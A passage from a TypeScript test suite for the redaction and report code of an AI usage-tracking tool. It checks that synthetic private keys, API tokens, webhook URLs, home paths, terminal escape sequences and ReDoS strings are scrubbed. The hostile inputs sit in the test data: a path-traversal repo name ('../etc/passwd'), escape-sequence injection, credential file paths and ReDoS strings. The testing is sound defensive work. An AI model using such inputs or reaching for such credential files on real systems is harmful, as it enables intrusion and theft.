      synthPemBodyLine2,
      ["-----END", " RSA PRIVATE KEY-----"].join(""),
    ].join("\n");
    const synthCrlfPem = [
      ["-----BEGIN", " EC PRIVATE KEY-----"].join(""),
      "MHcCAQEEISyntheticEcBodyLineOnlyForUnitTests12345",
      ["-----END", " EC PRIVATE KEY-----"].join(""),
    ].join("\r\n");

    // 1. Direct scrubReportText checks
    const scrubbedPem = scrubReportText(`Before\n${synthMultiLinePem}\nAfter`, TEST_HOME);
    expect(scrubbedPem).toBe("Before [REDACTED] After");
    expect(scrubbedPem).not.toContain("PRIVATE KEY");
    expect(scrubbedPem).not.toContain(synthPemBodyLine1);
    expect(scrubbedPem).not.toContain(synthPemBodyLine2);

    const scrubbedCrlf = scrubReportText(`Start\r\n${synthCrlfPem}\r\nEnd`, TEST_HOME);
    expect(scrubbedCrlf).toBe("Start [REDACTED] End");
    expect(scrubbedCrlf).not.toContain("SyntheticEcBodyLineOnlyForUnitTests12345");

    const dirtyLine = [
      "\u001b[31mAlert\u001b[0m",
      "\u001b]0;evil-title\u0007",
      "\u009b32mC1CSI\u009d0;c1osc\u009c",
      "owned by alicedev",
      "at /Users/alicedev/projects/secret-repo/config.json",
      "and /home/bobdev/.env",
      "and C:\\Users\\alicedev\\creds.txt",
      "and file:///Users/alicedev/private.key",
      "and ~/.claude/tokens.json",
      "email alice.smith@corp.example.com",
      `uuid ${synthUuid}`,
      "opaque acct_987654321",
      synthAnthropic,
      synthOpenAi,
      synthGhClassic,
      synthGhFine,
      synthGlpat,
      synthGoogle,
      synthAws,
      synthHeadrace,
      synthBearer,
      synthHex,
      synthSlackWebhook,
      synthDiscordWebhook,
      synthPortWebhook,
      "https://api.example.com/hook?api_key=supersecretvalue123",
    ].join(" ");

    const scrubbed = scrubReportText(dirtyLine, TEST_HOME);
    for (const forbidden of [
      "\u001b",
      "\u009b",
      "\u009d",
      "\u009c",
      "\u0007",
      "evil-title",
      "c1osc",
      "alicedev",
      "bobdev",
      "/Users/",
      "/home/",
      "C:\\Users",
      "file://",
      "~/.claude",
      "alice.smith@corp.example.com",
      synthUuid,
      "acct_987654321",
      synthAnthropic,
      synthOpenAi,
      synthGhClassic,
      synthGhFine,
      synthGlpat,
      synthGoogle,
      synthAws,
      synthHeadrace,
      "payload123",
      synthHex,
      "SynthSlackSecretToken99",
      "SynthDiscordSecretToken99",
      "hooks.slack.com",
      "discord.com/api/webhooks",
      "secret999",
      "supersecretvalue123",
    ]) {
      expect(scrubbed).not.toContain(forbidden);
    }

    // 2. Reserved-word guard: if OS username is a reserved report word like "report",
    // paths under /Users/report/... are STILL redacted while the word "Report" in headings is preserved!
    const reservedHome = "/Users/report";
    const reservedCheck = scrubReportText(
      "Executive Report generated from /Users/report/private/keys.json",
      reservedHome,
    );
    expect(reservedCheck).toContain("Executive Report");
    expect(reservedCheck).not.toContain("/Users/report");
    expect(reservedCheck).not.toContain("keys.json");

    // 3. Full JSON & Markdown emission with multi-line PEM, secrets, and raw notifications superset
    const taintedNotifications = {
      enabled: true,
      ruleCount: 1,
      enabledRuleCount: 1,
      sent24h: 2,
      suppressed24h: 0,
      failed24h: 0,
      legacyEnvActive: false,
      // Untrusted extra fields simulating accidental raw config leakage:
      webhookUrl: synthSlackWebhook,
      rules: [{ id: "slack", webhookUrl: synthDiscordWebhook }],
      allowedWebhookHosts: ["hooks.slack.com"],
    } as unknown as NotificationsSummary;

    const report = buildExecutiveReport({
      nowMs: NOW,
      homeDir: TEST_HOME,
      notificationsSummary: taintedNotifications,
      drill: {
        resilienceScore: 68,
        grade: "D",
        scenarioCount: 6,
        passedScenarioCount: 4,
        faultDomainCount: 1,
        providerCount: 1,
        spofCount: 1,
        spofs: [`SPOF owned by alicedev in /Users/alicedev/secret:\n${synthMultiLinePem}`],
        topFindings: [
          `Webhook ${synthSlackWebhook} failed for alice@corp.example with ${synthAnthropic}`,
        ],
      },
    });

    const jsonStr = JSON.stringify(report);
    const mdStr = formatExecutiveReportMarkdown(report, TEST_HOME);

    for (const payload of [jsonStr, mdStr]) {
      expect(payload).not.toContain(synthPemBodyLine1);
      expect(payload).not.toContain(synthPemBodyLine2);
      expect(payload).not.toContain("PRIVATE KEY");
      expect(payload).not.toContain(synthAnthropic);
      expect(payload).not.toContain("SynthSlackSecretToken99");
      expect(payload).not.toContain("SynthDiscordSecretToken99");
      expect(payload).not.toContain("hooks.slack.com");
      expect(payload).not.toContain("alicedev");
      expect(payload).not.toContain("/Users/");
      expect(payload).not.toContain("alice@corp.example");
      expect(payload).not.toContain("allowedWebhookHosts");
      expect(payload).not.toContain("webhookUrl");
    }

    // Verify operationsReadiness.notifications contains ONLY safe summary keys
    expect(Object.keys(report.operationsReadiness.notifications).sort()).toEqual([
      "available",
      "enabled",
      "enabledRuleCount",
      "failed24h",
      "legacyEnvActive",
      "ruleCount",
      "sent24h",
      "suppressed24h",
    ]);
  });

  it("sanitizes repository spend slugs strictly via sanitizeSafeRepoName with ZERO host paths or PII", () => {
    const synthKey = ["sk", "ant", "api03", "SecretRepoNameToken1234567890"].join("-");
    const dirtyRepos: RepoUsageBreakdown[] = [
      {
        repo: "/Users/alicedev/projects/secret-client",
        inputTokens: 10_000,
        outputTokens: 2_000,
        totalTokens: 12_000,
        estimatedCostUsd: 15,
        turns: 10,
        sessions: 2,
        activeSessions: 0,
        stalledSessions: 0,
        providers: ["anthropic"],
        topModels: ["claude-opus-4-6", "/Users/alicedev/local-model"],
        byProvider: [],
      },
      {
        repo: "C:\\Users\\alicedev\\work\\win-app",
        inputTokens: 5_000,
        outputTokens: 1_000,
        totalTokens: 6_000,
        estimatedCostUsd: 8,
        turns: 4,
        sessions: 1,
        activeSessions: 0,
        stalledSessions: 0,
        providers: ["openai"],
        topModels: ["gpt-5.4"],
        byProvider: [],
      },
      {
        repo: "../etc/passwd",
        inputTokens: 2_000,
        outputTokens: 500,
        totalTokens: 2_500,
        estimatedCostUsd: 3,
        turns: 2,
        sessions: 1,
        activeSessions: 0,
        stalledSessions: 0,
        providers: ["openai"],
        topModels: ["gpt-5.4"],
        byProvider: [],
      },
      {
        repo: "alicedev",
        inputTokens: 4_000,
        outputTokens: 1_000,
        totalTokens: 5_000,
        estimatedCostUsd: 6,
        turns: 3,
        sessions: 1,
        activeSessions: 0,
        stalledSessions: 0,
        providers: ["anthropic"],
        topModels: ["claude-sonnet-4-6"],
        byProvider: [],
      },
      {
        repo: synthKey,
        inputTokens: 1_000,
        outputTokens: 500,
        totalTokens: 1_500,
        estimatedCostUsd: 2,
        turns: 1,
        sessions: 1,
        activeSessions: 0,
        stalledSessions: 0,
        providers: ["anthropic"],
        topModels: ["claude-sonnet-4-6"],
        byProvider: [],
      },
      {
        repo: "headrace",
        inputTokens: 40_000,
        outputTokens: 10_000,
        totalTokens: 50_000,
        estimatedCostUsd: 55,
        turns: 30,
        sessions: 5,
        activeSessions: 1,
        stalledSessions: 0,
        providers: ["anthropic"],
        topModels: ["claude-opus-4-6"],
        byProvider: [],
      },
    ];

    const report = buildExecutiveReport({
      repoSpend: dirtyRepos,
      nowMs: NOW,
      homeDir: TEST_HOME,
    });

    const repoNames = report.spendAndHistory.repoSpend.map((r) => r.repo);
    expect(repoNames).toContain("headrace");
    expect(repoNames).toContain("unknown");
    expect(repoNames).toHaveLength(2);

    const unknownRow = report.spendAndHistory.repoSpend.find((r) => r.repo === "unknown");
    expect(unknownRow?.estimatedCostUsd).toBe(34);
    expect(unknownRow?.topModels).not.toContain("/Users/alicedev/local-model");

    const serialized = `${JSON.stringify(report)}\n${formatExecutiveReportMarkdown(report, TEST_HOME)}`;
    expect(serialized).not.toContain("secret-client");
    expect(serialized).not.toContain("win-app");
    expect(serialized).not.toContain("/Users/");
    expect(serialized).not.toContain("C:\\Users");
    expect(serialized).not.toContain("etc/passwd");
    expect(serialized).not.toContain("alicedev");
    expect(serialized).not.toContain(synthKey);
  });

  it("normalizes corrupted NaN, Infinity, -0, negative counts, and out-of-range scores inside projectSafeExecutiveReport", () => {
    const base = buildExecutiveReport(makeFullSignals());
    const corrupted: ExecutiveReport = {
      ...base,
      days: 999,
      executiveSummary: {
        ...base.executiveSummary,
        blendedRoiMultiple: Number.NaN,
        monthlySubscriptionCostUsd: -50,
        projectedMonthlyApiValueUsd: Number.POSITIVE_INFINITY,
        netMonthlyValueUsd: -0,
        projectedRolloverWasteUsd: Number.NaN,
        cacheHitPct: 142.5,
        netCacheSavingsUsd: -0,
        criticalAlertCount: -3,
      },
      resilience: {
        ...base.resilience,
        available: true,
        resilienceScore: 135,
        grade: "Z" as unknown as ExecutiveReport["resilience"]["grade"],
        survivalRatePct: -20,
      },
    };

    const safe = projectSafeExecutiveReport(corrupted, TEST_HOME);
    assertNoBadNumbersOrUndefined(safe);
    expect(safe.days).toBe(DEFAULT_REPORT_DAYS);
    expect(safe.executiveSummary.blendedRoiMultiple).toBeNull();
    expect(safe.executiveSummary.monthlySubscriptionCostUsd).toBe(0);
    expect(safe.executiveSummary.projectedMonthlyApiValueUsd).toBe(0);
    expect(Object.is(safe.executiveSummary.netMonthlyValueUsd, -0)).toBe(false);
    expect(safe.executiveSummary.cacheHitPct).toBe(100);
    expect(safe.executiveSummary.criticalAlertCount).toBe(0);
    expect(safe.resilience.resilienceScore).toBe(100);
    expect(safe.resilience.grade).toBe("A");
    expect(safe.resilience.survivalRatePct).toBe(0);

    const md = formatExecutiveReportMarkdown(corrupted, TEST_HOME);
    expect(md).not.toContain("NaN");
    expect(md).not.toContain("Infinity");
    expect(md).not.toContain("undefined");
    expect(md).not.toMatch(/-0(?:\.0+)?\b/);
  });

  it("triggers attention state on operational warnings and escapes Markdown table pipes safely", () => {
    const signals = makeFullSignals();
    const baseEff = signals.efficiency;
    if (!baseEff) throw new Error("Expected efficiency fixture");
    signals.efficiency = {
      ...baseEff,
      totals: {
        ...baseEff.totals,
        grossCacheSavingsUsd: 1.0,
        cacheCreationOverheadUsd: 4.5,
        netCacheSavingsUsd: -3.5,
      },
      stickyRouting: {
        ...baseEff.stickyRouting,
        stickySwitches: 4,
        hitRate: 0.72,
        hitRatePct: 72,
      },
    };
    signals.schedules = [
      ...(signals.schedules ?? []),
      {
        schemaVersion: 1,
        id: "broken-job",
        kind: "autopilot_tick",
        enabled: true,
        intervalMinutes: 60,
        createdAt: iso(NOW - DAY_MS),
        updatedAt: iso(NOW - HOUR_MS),
        lastRunAt: iso(NOW - 30 * 60_000),
        lastStatus: "error",
        nextRunAt: iso(NOW + 30 * 60_000),
        runCount: 2,
        recentRuns: [],
      },
    ];
    signals.notificationsSummary = {
      enabled: true,
      ruleCount: 2,
      enabledRuleCount: 2,
      sent24h: 1,
      suppressed24h: 0,
      failed24h: 2,
      legacyEnvActive: false,
    };

    const report = buildExecutiveReport(signals);
    expect(report.executiveSummary.overallHealth).toBe("attention");
    expect(report.operationsReadiness.scheduler.errorCount).toBe(1);
    expect(report.operationsReadiness.notifications.failed24h).toBe(2);
    expect(report.recommendations.some((r) => r.commandHint === "headrace efficiency")).toBe(true);
    expect(report.recommendations.some((r) => r.commandHint === "headrace schedule list")).toBe(
      true,
    );
    expect(report.recommendations.some((r) => r.commandHint === "headrace notify status")).toBe(
      true,
    );

    // Pipe characters inside labels must be escaped in Markdown tables
    const withPipeLabel: ExecutiveReport = {
      ...report,
      subscriptions: {
        ...report.subscriptions,
        units: report.subscriptions.units.map((u, idx) =>
          idx === 0 ? { ...u, label: "Claude | Max | Team" } : u,
        ),
      },
    };
    const md = formatExecutiveReportMarkdown(withPipeLabel, TEST_HOME);
    expect(md).toContain("Claude \\| Max \\| Team");
  });

  it("executes scrubReportText in linear O(N) time (< 150ms) on adversarial ReDoS inputs", () => {
    const adversarialInputs = [
      "a".repeat(64_000),
      `a@${"a.".repeat(32_000)}1`,
      `https://example.com/${".".repeat(64_000)}x`,
    ];

    for (const payload of adversarialInputs) {
      const startMs = performance.now();
      const scrubbed = scrubReportText(payload, TEST_HOME);
      const elapsedMs = performance.now() - startMs;
      expect(elapsedMs).toBeLessThan(150);
      expect(typeof scrubbed).toBe("string");
    }

    // Confirm normal email and trailing-punctuation webhook URL scrubbing remain intact
    expect(scrubReportText("Contact alice.ops@sub.example.com for support.", TEST_HOME)).toBe(
      "Contact [redacted-email] for support.",
    );
    const webhookWithTrailingPunct = [
      "https://hooks.slack.com",
      "services",
      "T0001",
      "B0002",
      "synthTok99...",
    ].join("/");
    expect(scrubReportText(`Check ${webhookWithTrailingPunct}`, TEST_HOME)).toBe(
      "Check [REDACTED_WEBHOOK_URL]...",
    );
  });
});
